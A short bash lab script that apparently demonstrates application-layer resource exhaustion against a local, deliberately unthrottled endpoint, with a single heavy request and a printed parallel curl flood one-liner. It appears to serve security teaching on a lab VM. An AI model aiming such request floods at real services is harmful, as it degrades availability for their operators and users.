#!/usr/bin/env bash
# =============================================================================
# Lab: Application-layer resource exhaustion (CPU-bound handler)
# Endpoint: GET /api/stress/expensive?iterations=N
# Intended weakness: expensive work per request, no per-user rate limit.
# Requires: Bearer token.
#
# WARNING: Can peg one CPU core. Run only on your own machine / lab VM.
# =============================================================================
set -euo pipefail

BASE_URL="${BASE_URL:-http://127.0.0.1:8000}"
ITERATIONS="${ITERATIONS:-500000}"

if [[ -z "${TOKEN:-}" ]]; then
  echo "[!] export TOKEN=<jwt from login>"
  exit 1
fi

echo "[*] Single request iterations=${ITERATIONS} (adjust ITERATIONS env)"
time curl -sS "${BASE_URL}/api/stress/expensive?iterations=${ITERATIONS}" \
  -H "Authorization: Bearer ${TOKEN}" | jq .

echo
echo "[*] For a naive flood demo (parallel), use with care in lab only:"
echo "    seq 1 5 | xargs -P5 -I{} curl -sS '${BASE_URL}/api/stress/expensive?iterations=200000' -H \"Authorization: Bearer \${TOKEN}\" &"
